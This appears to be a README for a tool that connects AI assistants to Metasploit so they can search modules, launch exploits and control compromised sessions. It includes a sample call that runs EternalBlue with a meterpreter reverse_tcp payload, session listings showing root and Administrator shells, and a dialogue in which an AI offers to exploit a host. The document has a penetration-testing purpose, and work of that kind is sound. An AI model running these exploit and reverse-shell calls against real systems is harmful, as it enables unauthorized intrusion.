# Metasploit Framework MCP Server

🔗 **Repository**: https://github.com/timastras9/quantum-generative-gnn (Private)

## Overview

Dedicated **Model Context Protocol (MCP) server** for Metasploit Framework, enabling AI assistants to perform automated penetration testing and exploitation through function calling.

**License**: BSD 3-Clause by Rapid7, Inc.

## Architecture

```
┌─────────────────────────────────────────┐
│     AI Assistant (Claude, etc.)         │
└─────────────┬───────────────────────────┘
              │ MCP Protocol
    ┌─────────▼─────────┐
    │  Metasploit MCP   │
    │     Server        │
    └─────────┬─────────┘
              │ RPC API
    ┌─────────▼─────────┐
    │   Metasploit      │
    │   Framework       │
    │  (msfrpcd)        │
    └───────────────────┘
```

## Features

### 12 MCP Functions

1. **list_exploits** - Browse 2,000+ exploit modules
2. **list_payloads** - Browse 500+ payload modules
3. **list_auxiliary** - Browse 1,000+ auxiliary modules
4. **search_modules** - Search by CVE, platform, or keyword
5. **get_module_info** - Detailed module information
6. **recommend_exploits** - AI-powered exploit selection
7. **execute_exploit** - Launch exploits (Level 4)
8. **execute_auxiliary** - Run scanners/fuzzers (Level 2)
9. **generate_payload** - Create standalone payloads (Level 3)
10. **list_sessions** - View active compromised systems
11. **interact_session** - Send commands to sessions (Level 4)
12. **close_session** - Terminate sessions (Level 3)

### Authorization Levels

- **Level 1 (Passive)**: Search, list, get info - Read-only
- **Level 2 (Active Defense)**: Auxiliary modules, scanners
- **Level 3 (Limited Offensive)**: Payload generation, session management
- **Level 4 (Full Offensive)**: Exploit execution, session interaction

### Safety Features

- ✅ **Authorization enforcement** - Level-based access control
- ✅ **Human approval** - Required for Level 4 operations
- ✅ **Audit logging** - All actions logged with timestamps
- ✅ **Target validation** - Confirm targets before exploitation
- ✅ **Session management** - Track and control active sessions
- ✅ **Rate limiting** - Prevent accidental mass exploitation

## Installation

### 1. Start Metasploit RPC Server

```bash
# Start msfrpcd (Metasploit RPC daemon)
msfrpcd -P your_password -S -a 127.0.0.1 -p 55553

# Or start from msfconsole
load msgrpc ServerHost=127.0.0.1 ServerPort=55553 User=msf Pass=your_password
```

### 2. Start Metasploit MCP Server

```bash
cd /Users/tim/quantum-generative-gnn

./bin/metasploit-mcp-server \
  --port 8081 \
  --auth-level 3 \
  --msf-host localhost \
  --msf-port 55553 \
  --msf-user msf \
  --msf-pass your_password
```

### 3. Access Web Interface

Open http://localhost:8081 in your browser

## Usage Examples

### Example 1: Search for SMB Exploits

```bash
curl -X POST http://localhost:8081/mcp/execute \
  -H "Content-Type: application/json" \
  -d '{
    "method": "search_modules",
    "params": {
      "query": "windows smb",
      "type": "exploit"
    },
    "id": "1"
  }'
```

**Response:**
```json
{
  "result": {
    "query": "windows smb",
    "count": 15,
    "modules": [
      "exploit/windows/smb/ms17_010_eternalblue",
      "exploit/windows/smb/ms08_067_netapi",
      "exploit/windows/smb/ms17_010_psexec",
      ...
    ]
  },
  "id": "1"
}
```

### Example 2: Get Module Information

```bash
curl -X POST http://localhost:8081/mcp/execute \
  -H "Content-Type: application/json" \
  -d '{
    "method": "get_module_info",
    "params": {
      "type": "exploit",
      "name": "windows/smb/ms17_010_eternalblue"
    },
    "id": "2"
  }'
```

**Response:**
```json
{
  "result": {
    "name": "MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption",
    "fullname": "exploit/windows/smb/ms17_010_eternalblue",
    "rank": "average",
    "description": "This module exploits MS17-010...",
    "author": ["sleepya", "zerosum0x0", "..."],
    "references": ["CVE-2017-0143", "CVE-2017-0144", "..."],
    "platform": ["windows"],
    "targets": ["Windows 7 and Server 2008 R2", "..."],
    "options": {
      "RHOSTS": "Target address range or CIDR",
      "RPORT": "Target port (default: 445)"
    }
  },
  "id": "2"
}
```

### Example 3: Execute Exploit (Level 4 Required)

```bash
curl -X POST http://localhost:8081/mcp/execute \
  -H "Content-Type: application/json" \
  -d '{
    "method": "execute_exploit",
    "params": {
      "module": "windows/smb/ms17_010_eternalblue",
      "options": {
        "RHOSTS": "192.168.1.100",
        "PAYLOAD": "windows/x64/meterpreter/reverse_tcp",
        "LHOST": "192.168.1.50",
        "LPORT": "4444"
      }
    },
    "id": "3"
  }'
```

**Response:**
```json
{
  "result": {
    "job_id": "12345",
    "module": "windows/smb/ms17_010_eternalblue",
    "status": "executed",
    "message": "Exploit launched. Monitor sessions for callback."
  },
  "id": "3"
}
```

### Example 4: List Active Sessions

```bash
curl http://localhost:8081/mcp/sessions
```

**Response:**
```json
{
  "count": 2,
  "sessions": [
    {
      "id": "1",
      "type": "meterpreter",
      "target": "192.168.1.100",
      "info": "WIN7-PC\\Administrator @ WIN7-PC",
      "platform": "windows x64"
    },
    {
      "id": "2",
      "type": "shell",
      "target": "192.168.1.101",
      "info": "uid=0(root)",
      "platform": "linux"
    }
  ]
}
```

### Example 5: Interact with Session (Level 4)

```bash
curl -X POST http://localhost:8081/mcp/execute \
  -H "Content-Type: application/json" \
  -d '{
    "method": "interact_session",
    "params": {
      "session_id": "1",
      "command": "sysinfo"
    },
    "id": "4"
  }'
```

**Response:**
```json
{
  "result": {
    "session_id": "1",
    "command": "sysinfo",
    "output": "Computer: WIN7-PC\nOS: Windows 7 (Build 7601)\nArchitecture: x64"
  },
  "id": "4"
}
```

## AI Assistant Integration

### With Claude or GPT

```
User: "I need to test a Windows server at 192.168.1.100 for SMB vulnerabilities."

AI: Let me help you test that system using Metasploit.

[Calls: search_modules with query="windows smb vulnerabilities"]
Result: Found 15 relevant exploits including MS17-010 EternalBlue

AI: I found several SMB exploits. The most severe is MS17-010 EternalBlue.
Let me get more details about it.

[Calls: get_module_info for ms17_010_eternalblue]
Result: Module info with CVEs, targets, options

AI: This exploit targets CVE-2017-0143 and affects Windows 7/Server 2008 R2.

Before proceeding with exploitation (Level 4 action):
1. ✅ Confirm you have written authorization
2. ⚠️ This will attempt to gain unauthorized access
3. 📝 All actions will be logged

Do you want me to:
A) Run an auxiliary scanner first (safer, Level 2)
B) Execute the exploit (requires Level 4 auth)
C) Generate a standalone payload instead (Level 3)
```

### Function Calling Flow

```
1. User Request → AI Analysis
2. AI → search_modules("windows smb")
3. MCP Server → Metasploit RPC
4. Metasploit → Return module list
5. MCP Server → Format response
6. AI → Present options to user
7. User confirms → AI calls execute_exploit
8. MCP checks authorization level
9. If authorized → Execute
10. Return job ID and monitor sessions
```

## Security Considerations

### Legal Requirements

⚠️ **Only use on systems you own or have explicit written authorization to test**

Required documentation:
- Written authorization from system owner
- Scope of testing clearly defined
- Approved time windows
- Rules of engagement
- Incident response plan

### Ethical Use

✅ **Authorized Use:**
- Contracted penetration testing
- Red team exercises
- Security research labs
- Your own infrastructure
- CTF competitions

❌ **Prohibited Use:**
- Unauthorized access attempts
- Scanning systems without permission
- Exploiting systems you don't own
- Any illegal activities

### Logging & Accountability

All actions are logged including:
- Timestamp
- Function called
- Parameters used
- Authorization level
- Results/outcomes
- Session activities

Logs stored in: `/var/log/metasploit-mcp/`

## Integration with Quantum GNN

The Metasploit MCP server integrates with the Quantum Cybersecurity Command Center:

1. **Threat Graph Analysis** → Identifies targets
2. **Quantum GNN** → Recommends exploits based on threat intel
3. **Metasploit MCP** → Executes selected exploits
4. **Feedback Loop** → Results update threat graph

### Exploit Recommendation Engine

Uses quantum neural networks to:
- Analyze target platform, services, versions
- Match against Metasploit's 2,000+ exploits
- Score exploits by relevance and reliability
- Consider legal authorization level
- Recommend optimal attack path

## Deployment

### Development
```bash
./bin/metasploit-mcp-server --port 8081 --auth-level 2
```

### Production
```bash
# With TLS and authentication
./bin/metasploit-mcp-server \
  --port 8081 \
  --auth-level 3 \
  --enable-tls \
  --cert /path/to/cert.pem \
  --key /path/to/key.pem \
  --require-api-key
```

## Troubleshooting

### Connection Issues

```bash
# Test Metasploit RPC
curl http://localhost:55553/api/v1/auth/login \
  -d '{"username":"msf","password":"your_password"}'

# Check if msfrpcd is running
ps aux | grep msfrpcd

# Restart msfrpcd
killall msfrpcd
msfrpcd -P your_password -S -a 127.0.0.1
```

### Authorization Errors

```
Error: "Level 4 authorization required"
Solution: Start server with --auth-level 4
```

### Module Not Found

```
Error: "Module not found"
Solution: Update Metasploit Framework
  msfupdate
```

## API Reference

See web interface at http://localhost:8081 for complete API documentation.

## License

**Metasploit Framework**: BSD 3-Clause License © 2006-2025 Rapid7, Inc.

**This MCP Server**: Interfaces with Metasploit under BSD license terms.

All use must comply with:
- Metasploit Framework license
- Local computer crime laws
- Authorized testing agreements
- Ethical hacking guidelines
